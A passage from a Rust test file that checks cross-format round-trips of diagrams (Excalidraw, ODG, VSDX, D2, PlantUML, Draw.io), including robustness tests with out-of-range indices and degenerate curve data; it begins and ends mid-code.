        Ok(())
    });

    // 118. `.excalidraw` -> `.odiagram` -> `.odg` -> `.odiagram` cross-format round-trip.
    r.run("excalidraw-to-odiagram-to-odg-to-odiagram", || {
        let ex_json = br##"{
  "type": "excalidraw",
  "version": 2,
  "source": "https://excalidraw.com",
  "elements": [
    { "id": "r1", "type": "rectangle", "x": 80, "y": 80, "width": 180, "height": 90,
      "strokeColor": "#1e3a8a", "backgroundColor": "#dbeafe", "fillStyle": "solid",
      "strokeWidth": 2, "strokeStyle": "solid", "opacity": 100,
      "link": "https://atrium.example/excalidraw-odg",
      "boundElements": [{"id": "t1", "type": "text"}, {"id": "a1", "type": "arrow"}] },
    { "id": "t1", "type": "text", "x": 100, "y": 110, "width": 140, "height": 25,
      "text": "Client App", "fontSize": 18, "fontFamily": 2, "containerId": "r1" },
    { "id": "e1", "type": "ellipse", "x": 420, "y": 80, "width": 170, "height": 90,
      "strokeColor": "#14532d", "backgroundColor": "#dcfce7", "fillStyle": "solid",
      "strokeWidth": 2, "strokeStyle": "dashed", "opacity": 100,
      "boundElements": [{"id": "t2", "type": "text"}, {"id": "a1", "type": "arrow"}] },
    { "id": "t2", "type": "text", "x": 445, "y": 110, "width": 120, "height": 25,
      "text": "Auth Service", "fontSize": 18, "fontFamily": 2, "containerId": "e1" },
    { "id": "a1", "type": "arrow", "x": 260, "y": 125, "width": 160, "height": 0,
      "strokeColor": "#111827", "strokeWidth": 2, "points": [[0, 0], [160, 0]],
      "startBinding": {"elementId": "r1", "focus": 0, "gap": 4},
      "endBinding": {"elementId": "e1", "focus": 0, "gap": 4},
      "endArrowhead": "arrow",
      "boundElements": [{"id": "t3", "type": "text"}] },
    { "id": "t3", "type": "text", "x": 310, "y": 100, "width": 60, "height": 20,
      "text": "OAuth2", "fontSize": 14, "fontFamily": 2, "containerId": "a1" }
  ],
  "appState": {}
}"##;
        let (d1, _) = excalidraw::read(ex_json).map_err(|e| format!("excalidraw::read: {e}"))?;
        let od1 = write_diagram(&d1, None).map_err(|e| format!("write .odiagram 1: {e}"))?;
        let d2 = read_diagram(&od1).map_err(|e| format!("read .odiagram 1: {e}"))?;
        let odg_bytes = odg::write_bytes(&d2)?;
        let (d3, _) = odg::read(&odg_bytes).map_err(|e| format!("odg::read: {e}"))?;
        let od2 = write_diagram(&d3, None).map_err(|e| format!("write .odiagram 2: {e}"))?;
        let d4 = read_diagram(&od2).map_err(|e| format!("read .odiagram 2: {e}"))?;

        assert_diagram_finite(&d4, "excalidraw-odg-rt")?;
        assert_contains_labels(&d4, &["Client App", "Auth Service", "OAuth2"], "excalidraw-odg-rt")?;
        if d4.pages[0].connects.len() < 2 {
            return Err(format!("excalidraw->odg lost arrow bindings: {}", d4.pages[0].connects.len()));
        }
        let has_safe_link = d4.pages[0]
            .shapes
            .iter()
            .any(|s| s.hyperlinks.iter().any(|h| h.address == "https://atrium.example/excalidraw-odg"));
        if !has_safe_link {
            return Err("excalidraw->odg lost safe https:// hyperlink".into());
        }
        if draw_page(&d4, 0, &StubFonts, &DrawOptions::default()).is_empty() {
            return Err("draw_page produced 0 items after excalidraw->odg".into());
        }
        Ok(())
    });

    // 119. Multi-page `.odg` with grouped shapes (`<draw:g>`) & rotated shapes round-trip.
    r.run("odg-multipage-grouped-and-rotated-shapes-roundtrip", || {
        let mut doc = Diagram::new();
        doc.title = "Groups and Rotations".into();

        // Page 1: Group containing 2 boxes (one rotated +30 deg) + standalone rotated ellipse (-45 deg).
        let mut p1 = Page::new(1, "GroupsPage");
        p1.width_in = 12.0;
        p1.height_in = 8.0;
        let mut c1 = Shape::new_rect(11, 0.2, 0.2, 1.8, 1.0);
        c1.name = "ChildPlain".into();
        c1.text = ShapeText::plain("Child Plain");
        let mut c2 = Shape::new_rect(12, 2.5, 0.4, 1.8, 1.0);
        c2.name = "ChildRotated".into();
        c2.xform.angle = std::f64::consts::FRAC_PI_6;
        c2.text = ShapeText::plain("Child Rotated");
        let mut grp = Shape::new_rect(10, 1.0, 2.0, 5.0, 2.5);
        grp.kind = ShapeKind::Group;
        grp.name = "ClusterGroup".into();
        grp.geoms.clear();
        grp.children = vec![11, 12];

        let mut rot_ell = Shape::new_rect(13, 7.5, 3.0, 2.4, 1.2);
        rot_ell.name = "TiltedEllipse".into();
        rot_ell.geoms = vec![GeomSection::unit_ellipse(2.4, 1.2)];
        rot_ell.xform.angle = -std::f64::consts::FRAC_PI_4;
        rot_ell.text = ShapeText::plain("Tilted");

        p1.add_shape(c1);
        p1.add_shape(c2);
        p1.top_level.retain(|&id| id != 11 && id != 12);
        p1.add_shape(grp);
        p1.add_shape(rot_ell);

        // Page 2: Nested group + rotated diamond custom-shape (+60 deg).
        let mut p2 = Page::new(2, "NestedPage");
        p2.width_in = 11.0;
        p2.height_in = 8.5;
        let mut leaf = Shape::new_rect(22, 0.3, 0.3, 1.6, 0.9);
        leaf.name = "InnerLeaf".into();
        leaf.text = ShapeText::plain("Inner Leaf");
        let mut inner_g = Shape::new_rect(21, 0.5, 0.5, 2.5, 1.6);
        inner_g.kind = ShapeKind::Group;
        inner_g.name = "InnerGroup".into();
        inner_g.geoms.clear();
        inner_g.children = vec![22];
        let mut outer_g = Shape::new_rect(20, 1.0, 3.0, 4.0, 3.0);
        outer_g.kind = ShapeKind::Group;
        outer_g.name = "OuterGroup".into();
        outer_g.geoms.clear();
        outer_g.children = vec![21];

        let mut rot_dia = Shape::new_rect(23, 6.5, 3.5, 2.0, 1.5);
        rot_dia.name = "RotatedDiamond".into();
        rot_dia.geoms = vec![GeomSection {
            ix: 0,
            rows: vec![GeomRow::Preset { name: "diamond".into(), adj: Vec::new() }],
            ..Default::default()
        }];
        rot_dia.xform.angle = std::f64::consts::FRAC_PI_3;
        rot_dia.text = ShapeText::plain("Diamond60");

        p2.add_shape(leaf);
        p2.add_shape(inner_g);
        p2.top_level.retain(|&id| id != 22 && id != 21);
        p2.add_shape(outer_g);
        p2.add_shape(rot_dia);
        doc.pages = vec![p1, p2];

        let odg_bytes = odg::write_bytes(&doc)?;
        let arch = Archive::open(&odg_bytes).map_err(|e| e.to_string())?;
        let xml = String::from_utf8(
            arch.read_name("content.xml")
                .map_err(|e| e.to_string())?
                .ok_or("missing content.xml")?,
        )
        .map_err(|_| "content.xml not UTF-8")?;
        if !xml.contains("<draw:g ") || !xml.contains("draw:transform=\"rotate (") {
            return Err("missing <draw:g> or draw:transform rotate in emitted ODG".into());
        }

        let (rt, _) = odg::read(&odg_bytes).map_err(|e| e.to_string())?;
        assert_diagram_finite(&rt, "odg-119-rt")?;
        if rt.pages.len() != 2 {
            return Err(format!("expected 2 pages, got {}", rt.pages.len()));
        }
        let rp1 = &rt.pages[0];
        let rp2 = &rt.pages[1];
        let r_grp = rp1
            .shapes
            .iter()
            .find(|s| s.kind == ShapeKind::Group && s.name == "ClusterGroup")
            .ok_or("ClusterGroup lost on page 1")?;
        if r_grp.children.len() != 2 {
            return Err(format!("ClusterGroup expected 2 children, got {}", r_grp.children.len()));
        }
        let r_c2 = rp1
            .shapes
            .iter()
            .find(|s| s.name == "ChildRotated")
            .ok_or("ChildRotated lost")?;
        if (r_c2.xform.angle - std::f64::consts::FRAC_PI_6).abs() > 1e-2 {
            return Err(format!("ChildRotated angle drifted: {}", r_c2.xform.angle));
        }
        let r_ell = rp1
            .shapes
            .iter()
            .find(|s| s.name == "TiltedEllipse")
            .ok_or("TiltedEllipse lost")?;
        if (r_ell.xform.angle - (-std::f64::consts::FRAC_PI_4)).abs() > 1e-2 {
            return Err(format!("TiltedEllipse angle drifted: {}", r_ell.xform.angle));
        }
        let r_outer = rp2
            .shapes
            .iter()
            .find(|s| s.kind == ShapeKind::Group && s.name == "OuterGroup")
            .ok_or("OuterGroup lost on page 2")?;
        if r_outer.children.is_empty() {
            return Err("OuterGroup lost nested InnerGroup".into());
        }
        let r_dia = rp2
            .shapes
            .iter()
            .find(|s| s.name == "RotatedDiamond")
            .ok_or("RotatedDiamond lost on page 2")?;
        if (r_dia.xform.angle - std::f64::consts::FRAC_PI_3).abs() > 1e-2 {
            return Err(format!("RotatedDiamond angle drifted: {}", r_dia.xform.angle));
        }

        let nat = write_diagram(&rt, None).map_err(|e| e.to_string())?;
        let d_nat = read_diagram(&nat).map_err(|e| e.to_string())?;
        assert_diagram_finite(&d_nat, "odg-119-native")?;
        assert_contains_labels(&d_nat, &["Child Plain", "Child Rotated", "Tilted", "Inner Leaf", "Diamond60"], "odg-119-native")?;
        if draw_page(&d_nat, 0, &StubFonts, &DrawOptions::default()).is_empty()
            || draw_page(&d_nat, 1, &StubFonts, &DrawOptions::default()).is_empty()
        {
            return Err("draw_page produced 0 items for grouped/rotated ODG".into());
        }
        Ok(())
    });

    // 120. 12-hop cross-format endurance chain
    //      (`D2 -> .odiagram -> PlantUML -> .odiagram -> Excalidraw -> .odiagram -> ODG -> .odiagram -> VSDX -> .odiagram -> Draw.io -> .odiagram`).
    r.run("twelve-hop-cross-format-endurance-chain", || {
        let d2_src = br#"
direction: right
ingress: "Ingress Proxy"
engine: "Core Engine"
store: "Ledger Store"
ingress -> engine: "Dispatch"
engine -> store: "Commit"
"#;
        let expected_nodes = ["Ingress Proxy", "Core Engine", "Ledger Store"];

        // Hop 1: D2 -> Diagram
        let (h1, _) = d2::read(d2_src).map_err(|e| format!("hop1 d2::read: {e}"))?;
        assert_diagram_finite(&h1, "hop1-d2")?;
        assert_contains_labels(&h1, &expected_nodes, "hop1-d2")?;

        // Hop 2: -> .odiagram
        let b2 = write_diagram(&h1, None).map_err(|e| format!("hop2 write_diagram: {e}"))?;
        let h2 = read_diagram(&b2).map_err(|e| format!("hop2 read_diagram: {e}"))?;
        assert_diagram_finite(&h2, "hop2-odiagram")?;

        // Hop 3: -> PlantUML -> Diagram
        let puml_str = export_plantuml(&h2, 0).map_err(|e| format!("hop3 export_plantuml: {e}"))?;
        let (h3, _) = plantuml::read(puml_str.as_bytes()).map_err(|e| format!("hop3 plantuml::read: {e}"))?;
        assert_diagram_finite(&h3, "hop3-plantuml")?;
        assert_contains_labels(&h3, &expected_nodes, "hop3-plantuml")?;

        // Hop 4: -> .odiagram
        let b4 = write_diagram(&h3, None).map_err(|e| format!("hop4 write_diagram: {e}"))?;
        let h4 = read_diagram(&b4).map_err(|e| format!("hop4 read_diagram: {e}"))?;
        assert_diagram_finite(&h4, "hop4-odiagram")?;

        // Hop 5: -> Excalidraw -> Diagram
        let ex_bytes = excalidraw::write(&h4).map_err(|e| format!("hop5 excalidraw::write: {e}"))?;
        let (h5, _) = excalidraw::read(&ex_bytes).map_err(|e| format!("hop5 excalidraw::read: {e}"))?;
        assert_diagram_finite(&h5, "hop5-excalidraw")?;
        assert_contains_labels(&h5, &expected_nodes, "hop5-excalidraw")?;

        // Hop 6: -> .odiagram
        let b6 = write_diagram(&h5, None).map_err(|e| format!("hop6 write_diagram: {e}"))?;
        let h6 = read_diagram(&b6).map_err(|e| format!("hop6 read_diagram: {e}"))?;
        assert_diagram_finite(&h6, "hop6-odiagram")?;

        // Hop 7: -> ODG -> Diagram
        let odg_bytes = odg::write_bytes(&h6).map_err(|e| format!("hop7 odg::write: {e}"))?;
        let (h7, _) = odg::read(&odg_bytes).map_err(|e| format!("hop7 odg::read: {e}"))?;
        assert_diagram_finite(&h7, "hop7-odg")?;
        assert_contains_labels(&h7, &expected_nodes, "hop7-odg")?;

        // Hop 8: -> .odiagram
        let b8 = write_diagram(&h7, None).map_err(|e| format!("hop8 write_diagram: {e}"))?;
        let h8 = read_diagram(&b8).map_err(|e| format!("hop8 read_diagram: {e}"))?;
        assert_diagram_finite(&h8, "hop8-odiagram")?;

        // Hop 9: -> VSDX -> Diagram
        let vsdx_bytes = vsdx::write(&h8, Vec::new()).map_err(|e| format!("hop9 vsdx::write: {e}"))?;
        let (h9, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("hop9 vsdx::read: {e}"))?;
        assert_diagram_finite(&h9, "hop9-vsdx")?;
        assert_contains_labels(&h9, &expected_nodes, "hop9-vsdx")?;

        // Hop 10: -> .odiagram
        let b10 = write_diagram(&h9, None).map_err(|e| format!("hop10 write_diagram: {e}"))?;
        let h10 = read_diagram(&b10).map_err(|e| format!("hop10 read_diagram: {e}"))?;
        assert_diagram_finite(&h10, "hop10-odiagram")?;

        // Hop 11: -> Draw.io (compressed) -> Diagram
        let drawio_bytes =
            drawio::write_compressed(&h10).map_err(|e| format!("hop11 drawio::write_compressed: {e}"))?;
        let (h11, _) = drawio::read(&drawio_bytes).map_err(|e| format!("hop11 drawio::read: {e}"))?;
        assert_diagram_finite(&h11, "hop11-drawio")?;
        assert_contains_labels(&h11, &expected_nodes, "hop11-drawio")?;

        // Hop 12: -> final .odiagram + display list verification
        let b12 = write_diagram(&h11, None).map_err(|e| format!("hop12 write_diagram: {e}"))?;
        let h12 = read_diagram(&b12).map_err(|e| format!("hop12 read_diagram: {e}"))?;
        assert_diagram_finite(&h12, "hop12-odiagram")?;
        assert_contains_labels(&h12, &expected_nodes, "hop12-odiagram")?;
        if draw_page(&h12, 0, &StubFonts, &DrawOptions::default()).is_empty() {
            return Err("hop12 draw_page produced 0 items".into());
        }
        Ok(())
    });

    // 121. `.vsdx` multi-run `<cp>`/`<pp>` rich text (bold/italic/underline/color/size + bulleted paragraphs)
    //      write -> read -> write round-trip + hostile out-of-range `<cp IX="999999"/>` / `<pp IX="999999"/>` safety.
    r.run("vsdx-rich-text-cp-pp-bullets-roundtrip-and-hostile-ix", || {
        let mut doc = Diagram::new();
        let mut s = Shape::new_rect(1, 2.5, 4.0, 4.5, 2.2);
        s.name = "ReleaseNotes".into();
        s.text = ShapeText {
            runs: vec![
                TextRun { text: "Highlights\n".into(), char_ix: 0, para_ix: 0, field_ix: None },
                TextRun { text: "• Critical ".into(), char_ix: 1, para_ix: 1, field_ix: None },
                TextRun { text: "fix ".into(), char_ix: 2, para_ix: 1, field_ix: None },
                TextRun { text: "shipped\n".into(), char_ix: 3, para_ix: 1, field_ix: None },
                TextRun { text: "• Verified ".into(), char_ix: 1, para_ix: 1, field_ix: None },
                TextRun { text: "on arm64".into(), char_ix: 2, para_ix: 1, field_ix: None },
            ],
            char_styles: vec![
                CharStyle { ix: 0, font: "Inter".into(), size_pt: 14.0, color: Color::rgb(0x11, 0x18, 0x27), bold: true, ..Default::default() },
                CharStyle { ix: 1, font: "Inter".into(), size_pt: 11.0, color: Color::rgb(0xDC, 0x26, 0x26), bold: true, ..Default::default() },
                CharStyle { ix: 2, font: "Inter".into(), size_pt: 11.0, color: Color::rgb(0x1D, 0x4E, 0xD8), italic: true, ..Default::default() },
                CharStyle { ix: 3, font: "Inter".into(), size_pt: 10.5, color: Color::rgb(0x15, 0x80, 0x3D), underline: true, ..Default::default() },
            ],
            para_styles: vec![
                ParaStyle { ix: 0, align: HAlign::Center, ..Default::default() },
                ParaStyle { ix: 1, align: HAlign::Left, indent_left_in: 0.25, ..Default::default() },
            ],
            tabs: Vec::new(),
            fields: Vec::new(),
            xform: None,
        };
        doc.pages[0].add_shape(s);

        // Write -> Read -> Write -> Read idempotence.
        let b1 = vsdx::write(&doc, Vec::new()).map_err(|e| format!("vsdx::write 1: {e}"))?;
        let arch1 = Archive::open(&b1).map_err(|e| format!("zip open 1: {e}"))?;
        let p1_xml = String::from_utf8(
            arch1
                .read_name("visio/pages/page1.xml")
                .map_err(|e| format!("read page1.xml: {e}"))?
                .ok_or_else(|| "missing page1.xml".to_string())?,
        )
        .map_err(|e| format!("utf8 page1.xml: {e}"))?;
        if !p1_xml.contains(r#"<Cell N="Bullet" V="1"/>"#) {
            return Err("written VSDX missing Bullet cell on bulleted Paragraph row".into());
        }
        let (rt1, _) = vsdx::read(&b1).map_err(|e| format!("vsdx::read 1: {e}"))?;
        let rs1 = rt1.pages[0].shape(1).ok_or("missing shape 1 rt1")?;
        let expected_plain = "Highlights\n• Critical fix shipped\n• Verified on arm64";
        if rs1.text.plain_string() != expected_plain {
            return Err(format!("rt1 plain text mismatch: {:?}", rs1.text.plain_string()));
        }
        if rs1.text.char_styles.len() != 4
            || !rs1.text.char_styles[1].bold
            || !rs1.text.char_styles[2].italic
            || !rs1.text.char_styles[3].underline
            || rs1.text.char_styles[1].color != Color::rgb(0xDC, 0x26, 0x26)
            || (rs1.text.char_styles[0].size_pt - 14.0).abs() > 0.1
        {
            return Err(format!("rt1 char styles lost: {:?}", rs1.text.char_styles));
        }
        if rs1.text.para_styles.len() < 2
            || rs1.text.para_styles[0].align != HAlign::Center
            || rs1.text.para_styles[1].align != HAlign::Left
        {
            return Err(format!("rt1 para styles lost: {:?}", rs1.text.para_styles));
        }

        let b2 = vsdx::write(&rt1, Vec::new()).map_err(|e| format!("vsdx::write 2: {e}"))?;
        let (rt2, _) = vsdx::read(&b2).map_err(|e| format!("vsdx::read 2: {e}"))?;
        let rs2 = rt2.pages[0].shape(1).ok_or("missing shape 1 rt2")?;
        if rs2.text.plain_string() != expected_plain {
            return Err(format!("rt2 plain text mismatch: {:?}", rs2.text.plain_string()));
        }
        if draw_page(&rt2, 0, &StubFonts, &DrawOptions::default()).is_empty() {
            return Err("draw_page on rich bullet VSDX produced 0 items".into());
        }

        // Hostile out-of-range `<cp IX="999999"/>` & `<pp IX="999999"/>` safety.
        let hostile_page = r#"<?xml version="1.0" encoding="UTF-8"?>
<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes>
  <Shape ID="1" Name="HostileIx">
    <Cell N="PinX" V="2"/><Cell N="PinY" V="2"/><Cell N="Width" V="3"/><Cell N="Height" V="1"/>
    <Section N="Character"><Row IX="0"><Cell N="Style" V="1"/></Row></Section>
    <Section N="Paragraph"><Row IX="0"><Cell N="HorzAlign" V="0"/></Row></Section>
    <Text><pp IX="999999"/><cp IX="999999"/>HostileSafe<cp IX="4294967295"/>Tail</Text>
  </Shape>
</Shapes></PageContents>"#;
        let hostile_pkg = wrap_single_page(
            r#"<?xml version="1.0" encoding="UTF-8"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#,
            hostile_page,
            None,
        );
        let (hdoc, hloaded) = vsdx::read(&hostile_pkg).map_err(|e| format!("hostile cp/pp read: {e}"))?;
        let hs = hdoc.pages[0].shape(1).ok_or("missing hostile shape")?;
        if hs.text.plain_string() != "HostileSafeTail" {
            return Err(format!("hostile text lost: {:?}", hs.text.plain_string()));
        }
        if hs.text.runs.iter().any(|run| run.char_ix != 0 || run.para_ix != 0) {
            return Err(format!("hostile cp/pp indices not defaulted: {:?}", hs.text.runs));
        }
        if !hloaded.report.lines().iter().any(|l| l.starts_with("approximate\t")) {
            return Err("missing Kind::Approximate note for out-of-range cp/pp IX".into());
        }
        let _ = draw_page(&hdoc, 0, &StubFonts, &DrawOptions::default());
        Ok(())
    });

    // 122. `.vsdx` Master `Del="1"` override (deleted geometry section, deleted geometry row,
    //      deleted property row, and deleted User row stay deleted across inheritance & round-trip).
    r.run("vsdx-master-del-override-no-resurrection", || {
        let pkg = minimal_pkg(&[
            ("[Content_Types].xml", br#"<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/></Types>"#),
            ("_rels/.rels", br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#),
            ("visio/document.xml", br#"<?xml version="1.0" encoding="UTF-8"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#),
            ("visio/_rels/document.xml.rels", br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/masters" Target="masters/masters.xml"/><Relationship Id="rId2" Type="http://schemas.microsoft.com/visio/2010/relationships/pages" Target="pages/pages.xml"/></Relationships>"#),
            ("visio/masters/masters.xml", br#"<?xml version="1.0" encoding="UTF-8"?><Masters xmlns="http://schemas.microsoft.com/office/visio/2012/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Master ID="1" Name="ServiceMaster"><Rel r:id="rId1"/></Master></Masters>"#),
            ("visio/masters/_rels/masters.xml.rels", br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/master" Target="master1.xml"/></Relationships>"#),
            ("visio/masters/master1.xml", br#"<?xml version="1.0" encoding="UTF-8"?><MasterContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1" Name="MasterRoot"><Cell N="Width" V="2"/><Cell N="Height" V="1"/><Section N="Geometry" IX="0"><Row T="MoveTo" IX="1"><Cell N="X" V="0"/><Cell N="Y" V="0"/></Row><Row T="LineTo" IX="2"><Cell N="X" V="2"/><Cell N="Y" V="0"/></Row><Row T="LineTo" IX="3"><Cell N="X" V="2"/><Cell N="Y" V="1"/></Row><Row T="LineTo" IX="4"><Cell N="X" V="0"/><Cell N="Y" V="1"/></Row><Row T="LineTo" IX="5"><Cell N="X" V="0"/><Cell N="Y" V="0"/></Row></Section><Section N="Property"><Row N="Foo"><Cell N="Label" V="Secret" U="STR"/><Cell N="Value" V="MasterFoo" U="STR"/></Row><Row N="Tier"><Cell N="Label" V="Tier" U="STR"/><Cell N="Value" V="Gold" U="STR"/></Row></Section><Section N="User"><Row N="InternalTag"><Cell N="Value" V="from-master" U="STR"/></Row></Section></Shape></Shapes></MasterContents>"#),
            ("visio/pages/pages.xml", br#"<?xml version="1.0" encoding="UTF-8"?><Pages xmlns="http://schemas.microsoft.com/office/visio/2012/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Page ID="1" Name="Main"><Rel r:id="rId1"/></Page></Pages>"#),
            ("visio/pages/_rels/pages.xml.rels", br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/page" Target="page1.xml"/></Relationships>"#),
            ("visio/pages/page1.xml", br#"<?xml version="1.0" encoding="UTF-8"?><PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="10" Master="1" Name="DelAll"><Cell N="PinX" V="2"/><Cell N="PinY" V="4"/><Section N="Geometry" IX="0" Del="1"/><Section N="Property"><Row N="Foo" Del="1"/></Section><Section N="User"><Row N="InternalTag" Del="1"/></Section></Shape><Shape ID="11" Master="1" Name="DelRow"><Cell N="PinX" V="6"/><Cell N="PinY" V="4"/><Section N="Geometry" IX="0"><Row T="LineTo" IX="3" Del="1"/></Section><Section N="Property"><Row N="Tier"><Cell N="Value" V="Platinum" U="STR"/></Row></Section></Shape></Shapes></PageContents>"#),
        ]);

        let (doc, _) = vsdx::read(&pkg).map_err(|e| format!("vsdx::read: {e}"))?;
        let s10 = doc.pages[0].shape(10).ok_or("missing shape 10")?;
        if !resolve_geoms(&doc, s10, None).is_empty() {
            return Err("Del=1 Geometry section was resurrected from Master".into());
        }
        if s10.properties.iter().any(|p| p.name.eq_ignore_ascii_case("Foo")) {
            return Err("Del=1 Property Foo was resurrected from Master".into());
        }
        if !s10.properties.iter().any(|p| p.name == "Tier" && p.value == "Gold") {
            return Err(format!("non-deleted Master Property Tier lost: {:?}", s10.properties));
        }
        if resolve_cell(&doc, s10, "Prop.Foo", None).is_some() {
            return Err("resolve_cell(Prop.Foo) resurrected deleted property".into());
        }
        if resolve_cell(&doc, s10, "User.InternalTag", None).is_some() {
            return Err("resolve_cell(User.InternalTag) resurrected deleted user row".into());
        }

        let s11 = doc.pages[0].shape(11).ok_or("missing shape 11")?;
        let g11 = resolve_geoms(&doc, s11, None);
        if g11.len() != 1 || g11[0].rows.len() != 4 {
            return Err(format!("Row IX=3 Del=1 did not yield 4 surviving master rows: {:?}", g11));
        }
        if !s11.properties.iter().any(|p| p.name == "Tier" && p.value == "Platinum" && p.label == "Tier") {
            return Err(format!("local property override failed to preserve master label: {:?}", s11.properties));
        }

        // Write -> read round-trip must preserve Del="1" tombstones.
        let rt_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| format!("vsdx::write: {e}"))?;
        let (rt, _) = vsdx::read(&rt_bytes).map_err(|e| format!("vsdx::read rt: {e}"))?;
        let rs10 = rt.pages[0].shape(10).ok_or("missing rt shape 10")?;
        if !resolve_geoms(&rt, rs10, None).is_empty()
            || rs10.properties.iter().any(|p| p.name.eq_ignore_ascii_case("Foo"))
            || resolve_cell(&rt, rs10, "User.InternalTag", None).is_some()
        {
            return Err("Del=1 tombstones did not survive VSDX round-trip".into());
        }
        Ok(())
    });

    // 123. `.vsdx` complex `NURBSTo` + `EllipticalArcTo` + `SplineStart`/`SplineKnot`
    //      under rotation & flips + hostile degenerate knots / zero-radius arcs.
    r.run("vsdx-complex-curves-rotated-flipped-and-degenerate", || {
        let mut doc = Diagram::new();
        // Shape 1: rotated & flipped shape combining NURBSTo, EllipticalArcTo, and SplineStart/SplineKnot.
        let mut s1 = Shape::new_rect(1, 4.0, 4.0, 3.0, 2.0);
        s1.name = "RotatedCurves".into();
        s1.xform.angle = std::f64::consts::FRAC_PI_3;
        s1.xform.flip_x = true;
        s1.xform.flip_y = true;
        s1.geoms = vec![GeomSection {
            ix: 0,
            rows: vec![
                GeomRow::MoveTo { x: 0.0, y: 0.0 },
                GeomRow::EllipticalArcTo { x: 1.5, y: 1.0, a: 0.8, b: 1.2, c: 0.4, d: 1.75 },
                GeomRow::NurbsTo {
                    x: 2.8,
                    y: 0.6,
                    a: 1.0,
                    b: 1.0,
                    c: 0.0,
                    d: 1.0,
                    degree: 3,
                    x_rel: false,
                    y_rel: false,
                    pts: vec![
                        NurbsPoint { x: 1.9, y: 1.6, knot: 0.25, weight: 1.2 },
                        NurbsPoint { x: 2.4, y: 1.4, knot: 0.75, weight: 0.9 },
                    ],
                },
                GeomRow::SplineStart { x: 2.2, y: 0.2, a: 0.0, b: 0.0, c: 0.5, d: 2 },
                GeomRow::SplineKnot { x: 1.0, y: 0.1, a: 0.5 },
                GeomRow::SplineKnot { x: 0.0, y: 0.0, a: 1.0 },
            ],
            ..Default::default()
        }];
        doc.pages[0].add_shape(s1);

        // Shape 2: degenerate zero-radius & zero-aspect EllipticalArcTo + zero-span NURBS knot vector.
        let mut s2 = Shape::new_rect(2, 8.0, 4.0, 2.0, 1.5);
        s2.name = "DegenerateCurves".into();
        s2.xform.angle = -std::f64::consts::FRAC_PI_4;
        s2.xform.flip_x = true;
        s2.geoms = vec![GeomSection {
            ix: 0,
            rows: vec![
                GeomRow::MoveTo { x: 0.5, y: 0.5 },
                // Zero-radius (end == start) and zero aspect ratio d = 0.0
                GeomRow::EllipticalArcTo { x: 0.5, y: 0.5, a: 0.5, b: 0.5, c: 0.0, d: 0.0 },
                // Collinear arc with negative aspect ratio
                GeomRow::EllipticalArcTo { x: 1.5, y: 0.5, a: 1.0, b: 0.5, c: 0.2, d: -2.0 },
                // Zero-span all-equal knot vector (valid non-decreasing, degenerate span)
                GeomRow::NurbsTo {
                    x: 1.8,
                    y: 1.2,
                    a: 0.5,
                    b: 1.0,
                    c: 0.5,
                    d: 1.0,
                    degree: 3,
                    x_rel: false,
                    y_rel: false,
                    pts: vec![NurbsPoint { x: 1.6, y: 0.9, knot: 0.5, weight: 1.0 }],
                },
                // Degenerate decreasing spline knots
                GeomRow::SplineStart { x: 1.2, y: 1.0, a: 2.0, b: 5.0, c: 3.0, d: 3 },
                GeomRow::SplineKnot { x: 0.5, y: 0.5, a: 0.0 },
            ],
            ..Default::default()
        }];
        doc.pages[0].add_shape(s2);

        let bytes = vsdx::write(&doc, Vec::new()).map_err(|e| format!("vsdx::write: {e}"))?;
        let (rt, _) = vsdx::read(&bytes).map_err(|e| format!("vsdx::read: {e}"))?;
        assert_diagram_finite(&rt, "case123-rt")?;

        for sid in [1u32, 2u32] {
            let sh = rt.pages[0].shape(sid).ok_or_else(|| format!("missing shape {sid}"))?;
            let paths = lower_shape_geoms(&sh.geoms, sh.xform.width, sh.xform.height);
            if paths.is_empty() {
                return Err(format!("shape {sid} lowered to 0 paths"));
            }
            let xf = shape_to_parent(&sh.xform);
            let mut step_count = 0usize;
            for p in &paths {
                for st in &p.steps {
                    step_count += 1;
                    let check_pt = |lx: f64, ly: f64| -> Result<(), String> {
                        let (px, py) = apply(&xf, lx, ly);
                        if !lx.is_finite() || !ly.is_finite() || !px.is_finite() || !py.is_finite() {
                            return Err(format!("shape {sid} produced non-finite point ({lx},{ly})->({px},{py})"));
                        }
                        Ok(())
                    };
                    match *st {
                        PathStep::MoveTo(x, y) | PathStep::LineTo(x, y) => check_pt(x, y)?,
                        PathStep::CubicTo(x1, y1, x2, y2, x3, y3) => {
                            check_pt(x1, y1)?;
                            check_pt(x2, y2)?;
                            check_pt(x3, y3)?;
                        }
                        PathStep::Close => {}
                    }
                }
            }
            if step_count < 2 {
                return Err(format!("shape {sid} lowered to too few steps: {step_count}"));
            }
        }

        // Hostile decreasing NURBS knots & zero weight must be rejected cleanly without panic.
        let bad_nurbs_page = r#"<?xml version="1.0" encoding="UTF-8"?>
<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes>
  <Shape ID="1"><Cell N="Width" V="2"/><Cell N="Height" V="2"/>
    <Section N="Geometry" IX="0">
      <Row T="MoveTo" IX="1"><Cell N="X" V="0"/><Cell N="Y" V="0"/></Row>
